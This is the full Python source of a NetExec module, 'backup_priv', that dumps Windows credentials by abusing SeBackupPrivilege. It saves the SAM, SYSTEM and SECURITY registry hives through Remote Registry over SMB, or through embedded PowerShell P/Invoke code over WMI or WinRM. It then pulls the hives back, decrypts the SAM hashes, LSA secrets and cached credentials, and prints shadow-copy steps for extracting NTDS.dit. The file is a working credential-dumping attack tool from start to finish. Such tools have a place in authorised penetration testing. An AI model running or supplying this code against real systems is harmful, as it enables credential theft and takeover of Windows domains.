"""
Dump SAM hashes and LSA secrets via SeBackupPrivilege.

Over SMB: uses Remote Registry with REG_OPTION_BACKUP_RESTORE — no admin
or command execution needed. Works for Backup Operators directly.

Over WMI/WinRM: uses PowerShell P/Invoke to enable the privilege and
extract hives via registry APIs. Needs command execution access.

Usage:
  nxc smb   <dc> -u user -H hash -M backup_priv
  nxc wmi   <dc> -u user -H hash -M backup_priv
  nxc winrm <dc> -u user -p pass -M backup_priv
"""
import base64
import contextlib
import os
import random
import string
import tempfile

from impacket.examples.secretsdump import SAMHashes, LSASecrets, LocalOperations
from impacket.dcerpc.v5 import transport, rrp
from impacket.dcerpc.v5.rpcrt import RPC_C_AUTHN_GSS_NEGOTIATE
from nxc.helpers.misc import CATEGORY


PS_STAGE1 = r"""
Add-Type @"
using System;using System.Runtime.InteropServices;using System.Text;
public class BP {{
    [DllImport("advapi32.dll")] public static extern bool AdjustTokenPrivileges(IntPtr h,bool d,ref TP n,int l,IntPtr p,IntPtr r);
    [DllImport("advapi32.dll")] public static extern bool OpenProcessToken(IntPtr h,int a,ref IntPtr t);
    [DllImport("advapi32.dll")] public static extern bool LookupPrivilegeValue(string s,string n,ref long l);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegOpenKeyExW(IntPtr h,string s,int o,int sam,out IntPtr r);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegQueryInfoKeyW(IntPtr h,StringBuilder c,ref int l,IntPtr a,IntPtr b,IntPtr d2,IntPtr e,IntPtr f,IntPtr g,IntPtr i,IntPtr j,IntPtr k);
    [DllImport("advapi32.dll",CharSet=CharSet.Unicode)] public static extern int RegSaveKeyExW(IntPtr hKey,string lpFile,IntPtr lpSec,int flags);
    [DllImport("advapi32.dll")] public static extern int RegCloseKey(IntPtr h);
    [StructLayout(LayoutKind.Sequential,Pack=1)] public struct TP {{ public int Count;public long Luid;public int Attr; }}
    public static void EnablePriv(string priv) {{
        IntPtr tok=IntPtr.Zero;
        OpenProcessToken((IntPtr)(-1),0x28,ref tok);
        TP tp=new TP();tp.Count=1;tp.Attr=2;
        LookupPrivilegeValue(null,priv,ref tp.Luid);
        AdjustTokenPrivileges(tok,false,ref tp,0,IntPtr.Zero,IntPtr.Zero);
    }}
    public static string GetClass(string path) {{
        IntPtr h=IntPtr.Zero;
        int r=RegOpenKeyExW((IntPtr)0x80000002L,path,4,0x20019,out h);
        if(r!=0) return "ERR"+r;
        StringBuilder sb=new StringBuilder(256);int len=256;
        RegQueryInfoKeyW(h,sb,ref len,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero,IntPtr.Zero);
        RegCloseKey(h);
        return sb.ToString();
    }}
    public static int SaveHive(string subKey,string filePath) {{
        IntPtr h=IntPtr.Zero;
        int r=RegOpenKeyExW((IntPtr)0x80000002L,subKey,4,0x20019,out h);
        if(r!=0) return r;
        r=RegSaveKeyExW(h,filePath,IntPtr.Zero,2);
        RegCloseKey(h);
        return r;
    }}
}}
"@
[BP]::EnablePriv("SeBackupPrivilege")
[BP]::EnablePriv("SeRestorePrivilege")
$bk=""
foreach($n in "JD","Skew1","GBG","Data"){{
    $bk+=[BP]::GetClass("SYSTEM\CurrentControlSet\Control\Lsa\$n")
}}
Write-Output "BK:$bk"
$r=[BP]::SaveHive("SAM","{sam_path}")
if($r -eq 0){{"SAVE_SAM:ok"}}else{{"SAVE_SAM:ERR$r"}}
$r=[BP]::SaveHive("SECURITY","{sec_path}")
if($r -eq 0){{"SAVE_SEC:ok"}}else{{"SAVE_SEC:ERR$r"}}
"""

PS_B64_READ = "[Convert]::ToBase64String([IO.File]::ReadAllBytes('{path}'))"
PS_CLEANUP = "Remove-Item '{sam_path}','{sec_path}' -Force -ErrorAction SilentlyContinue"


def _unscramble_boot_key(hex_str):
    from binascii import unhexlify
    raw = unhexlify(hex_str)
    perm = [8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7]
    return bytes(raw[p] for p in perm)


class NXCModule:
    name = "backup_priv"
    description = "Dump SAM/LSA via SeBackupPrivilege (Remote Registry over SMB, PowerShell over WMI/WinRM)"
    supported_protocols = ["smb", "wmi", "winrm"]
    opsec_safe = False
    multiple_hosts = True
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self, context=None, module_options=None):
        self.context = context
        self.module_options = module_options
        self._ran = False

    def options(self, context, module_options):
        """
        SAM       Dump SAM hashes (default: true)
        LSA       Dump LSA secrets and cached creds (default: true)
        """
        self.dump_sam = module_options.get("SAM", "true").lower() == "true"
        self.dump_lsa = module_options.get("LSA", "true").lower() == "true"

    def on_login(self, context, connection):
        if self._ran:
            return
        self._ran = True
        self.context = context
        self.connection = connection
        self.proto = connection.__class__.__name__

        if self.proto == "smb":
            self._do_reg_dump(context, connection)
        elif self.proto in ("wmi", "winrm"):
            self._do_ps_dump(context, connection)
        else:
            context.log.display(f"Trying PowerShell approach for protocol: {self.proto}")
            self._do_ps_dump(context, connection)

    # ── SMB: Remote Registry approach (no admin needed) ──

    def _do_reg_dump(self, context, connection):
        context.log.display("Using Remote Registry (SeBackupPrivilege over SMB)...")
        try:
            connection.trigger_winreg()
        except Exception as e:
            context.log.fail(f"Could not start RemoteRegistry: {e}")
            return

        rpc = transport.DCERPCTransportFactory(r"ncacn_np:445[\pipe\winreg]")
        rpc.set_smb_connection(connection.conn)
        if connection.kerberos:
            rpc.set_kerberos(connection.kerberos, kdcHost=connection.kdcHost)
        dce = rpc.get_dce_rpc()
        if connection.kerberos:
            dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)

        rand = "".join(random.choices(string.ascii_lowercase, k=6))
        remote_names = {}
        hives_saved = {}

        try:
            dce.connect()
            dce.bind(rrp.MSRPC_UUID_RRP)

            for hive_name in ["SAM", "SYSTEM", "SECURITY"]:
                remote_file = f"bp_{rand}_{hive_name}"
                remote_names[hive_name] = remote_file
                output_path = f"\\\\{connection.host}\\SYSVOL\\{remote_file}"
                context.log.display(f"Saving HKLM\\{hive_name}...")
                try:
                    ans = rrp.hOpenLocalMachine(dce)
                    h_root = ans["phKey"]
                    ans2 = rrp.hBaseRegOpenKey(
                        dce, h_root, hive_name,
                        dwOptions=rrp.REG_OPTION_BACKUP_RESTORE | rrp.REG_OPTION_OPEN_LINK,
                        samDesired=rrp.KEY_READ,
                    )
                    try:
                        rrp.hBaseRegSaveKey(dce, ans2["phkResult"], output_path)
                    except Exception as save_err:
                        if "ALREADY_EXISTS" in str(save_err):
                            with contextlib.suppress(Exception):
                                connection.conn.deleteFile("SYSVOL", remote_file)
                            rrp.hBaseRegSaveKey(dce, ans2["phkResult"], output_path)
                        else:
                            raise save_err
                    hives_saved[hive_name] = True
                    context.log.success(f"Saved HKLM\\{hive_name} to SYSVOL")
                except Exception as e:
                    context.log.fail(f"Could not save HKLM\\{hive_name}: {e}")
                    hives_saved[hive_name] = False
        except Exception as e:
            context.log.fail(f"Registry connection error: {e}")
            return
        finally:
            with contextlib.suppress(Exception):
                dce.disconnect()

        if not hives_saved.get("SYSTEM"):
            context.log.fail("SYSTEM hive not saved — cannot extract boot key")
            self._reg_cleanup(connection, hives_saved, remote_names, context)
            return

        tmp_dir = tempfile.mkdtemp(prefix="backup_priv_")

        for hive_name in ["SAM", "SYSTEM", "SECURITY"]:
            if not hives_saved.get(hive_name):
                continue
            local_path = os.path.join(tmp_dir, hive_name)
            try:
                with open(local_path, "wb") as f:
                    connection.conn.getFile("SYSVOL", remote_names[hive_name], f.write)
                context.log.success(f"Downloaded {hive_name} ({os.path.getsize(local_path)} bytes)")
            except Exception as e:
                context.log.fail(f"Download {hive_name} failed: {e}")
                hives_saved[hive_name] = False

        self._decrypt_and_dump(context, tmp_dir, hives_saved)
        self._reg_cleanup(connection, hives_saved, remote_names, context)
        self._ntds_guidance(context)

    def _reg_cleanup(self, connection, hives_saved, remote_names, context):
        for hive_name in ["SAM", "SYSTEM", "SECURITY"]:
            if not hives_saved.get(hive_name):
                continue
            remote_file = remote_names.get(hive_name, hive_name)
            try:
                connection.conn.deleteFile("SYSVOL", remote_file)
                context.log.debug(f"Cleaned up {remote_file} from SYSVOL")
            except Exception:
                context.log.display(f"[!] Could not delete {remote_file} from SYSVOL — clean up manually")

    # ── WMI/WinRM: PowerShell approach ──

    def _do_ps_dump(self, context, connection):
        context.log.display("Using PowerShell P/Invoke (SeBackupPrivilege over command exec)...")
        rand = "".join(random.choices(string.ascii_lowercase, k=6))
        sam_path = f"C:\\Windows\\Temp\\bp_{rand}_sam"
        sec_path = f"C:\\Windows\\Temp\\bp_{rand}_sec"
        tmp_dir = tempfile.mkdtemp(prefix="backup_priv_")

        context.log.display("Enabling SeBackupPrivilege and extracting boot key...")
        ps1 = PS_STAGE1.format(sam_path=sam_path, sec_path=sec_path)
        output = self._ps(ps1)

        if not output:
            context.log.fail("No output from stage 1 — command execution failed or no privilege")
            return

        boot_key = None
        sam_ok = sec_ok = False

        for line in output.splitlines():
            line = line.strip()
            if line.startswith("BK:"):
                hex_str = line[3:]
                if hex_str.startswith("ERR"):
                    context.log.fail(f"Boot key read error: {hex_str}")
                elif len(hex_str) == 32:
                    try:
                        boot_key = _unscramble_boot_key(hex_str)
                    except Exception as e:
                        context.log.fail(f"Boot key decode error: {e}")
                else:
                    context.log.fail(f"Unexpected boot key length {len(hex_str)}: {hex_str[:40]}")
            elif line.startswith("SAVE_SAM:"):
                sam_ok = line == "SAVE_SAM:ok"
                if not sam_ok:
                    context.log.fail(f"SAM save: {line[9:]}")
            elif line.startswith("SAVE_SEC:"):
                sec_ok = line == "SAVE_SEC:ok"
                if not sec_ok:
                    context.log.fail(f"SECURITY save: {line[9:]}")

        if not boot_key:
            context.log.fail("Could not extract boot key")
            self._ps_cleanup(sam_path, sec_path)
            return

        from binascii import hexlify
        context.log.success(f"Boot key: 0x{hexlify(boot_key).decode()}")

        hives_saved = {"SYSTEM": True}
        local_sam = local_sec = None

        if sam_ok:
            context.log.display("Transferring SAM hive...")
            data = self._transfer_b64(sam_path)
            if data:
                local_sam = os.path.join(tmp_dir, "SAM")
                with open(local_sam, "wb") as f:
                    f.write(data)
                hives_saved["SAM"] = True
                context.log.success(f"SAM: {len(data)} bytes")
            else:
                context.log.fail("SAM transfer failed")

        if sec_ok:
            context.log.display("Transferring SECURITY hive...")
            data = self._transfer_b64(sec_path)
            if data:
                local_sec = os.path.join(tmp_dir, "SECURITY")
                with open(local_sec, "wb") as f:
                    f.write(data)
                hives_saved["SECURITY"] = True
                context.log.success(f"SECURITY: {len(data)} bytes")
            else:
                context.log.fail("SECURITY transfer failed")

        self._decrypt_and_dump(context, tmp_dir, hives_saved, boot_key=boot_key)
        self._ps_cleanup(sam_path, sec_path)
        self._ntds_guidance(context)

    def _ps(self, command):
        try:
            if self.proto == "wmi":
                return self.connection.execute_psh(command, True) or ""
            elif self.proto == "winrm":
                return self.connection.ps_execute(command, True) or ""
            else:
                return self.connection.execute(command, True) or ""
        except Exception as e:
            self.context.log.debug(f"PS exec error: {e}")
            return ""

    def _transfer_b64(self, remote_path):
        ps = PS_B64_READ.format(path=remote_path)
        b64 = self._ps(ps)
        if not b64 or not b64.strip():
            return None
        try:
            return base64.b64decode(b64.strip())
        except Exception as e:
            self.context.log.debug(f"Base64 decode error: {e}")
            return None

    def _ps_cleanup(self, sam_path, sec_path):
        try:
            self._ps(PS_CLEANUP.format(sam_path=sam_path, sec_path=sec_path))
        except Exception:
            pass

    # ── Shared: local decryption and output ──

    def _decrypt_and_dump(self, context, tmp_dir, hives_saved, boot_key=None):
        if boot_key is None and hives_saved.get("SYSTEM"):
            system_path = os.path.join(tmp_dir, "SYSTEM")
            if os.path.exists(system_path):
                try:
                    local_ops = LocalOperations(system_path)
                    boot_key = local_ops.getBootKey()
                    from binascii import hexlify
                    context.log.success(f"Boot key: 0x{hexlify(boot_key).decode()}")
                except Exception as e:
                    context.log.fail(f"Boot key extraction failed: {e}")
                    return

        if not boot_key:
            context.log.fail("No boot key available — cannot decrypt hives")
            return

        if hives_saved.get("SAM") and self.dump_sam:
            sam_path = os.path.join(tmp_dir, "SAM")
            if os.path.exists(sam_path):
                context.log.display("Dumping SAM hashes...")
                try:
                    sam = SAMHashes(
                        sam_path, boot_key, isRemote=False,
                        perSecretCallback=lambda s: context.log.highlight(s),
                    )
                    sam.dump()
                    sam.finish()
                except Exception as e:
                    context.log.fail(f"SAM dump error: {e}")

        if hives_saved.get("SECURITY") and self.dump_lsa:
            sec_path = os.path.join(tmp_dir, "SECURITY")
            if os.path.exists(sec_path):
                context.log.display("Dumping LSA secrets & cached creds...")
                try:
                    lsa = LSASecrets(
                        sec_path, boot_key, None, isRemote=False,
                        perSecretCallback=lambda secret_type, secret: context.log.highlight(secret),
                    )
                    lsa.dumpCachedHashes()
                    lsa.dumpSecrets()
                    lsa.finish()
                except Exception as e:
                    context.log.fail(f"LSA dump error: {e}")

    def _ntds_guidance(self, context):
        context.log.display("")
        context.log.display("[*] For NTDS.dit (full domain hashes) via shadow copy:")
        context.log.display("      diskshadow> set context clientaccessible")
        context.log.display("      diskshadow> add volume C: alias dcShadow")
        context.log.display("      diskshadow> create")
        context.log.display("      diskshadow> expose %dcShadow% Z:")
        context.log.display("      robocopy /B Z:\\Windows\\NTDS . ntds.dit")
        context.log.display("      reg save HKLM\\SYSTEM sys.bak")
        context.log.display("      impacket-secretsdump -ntds ntds.dit -system sys.bak LOCAL")
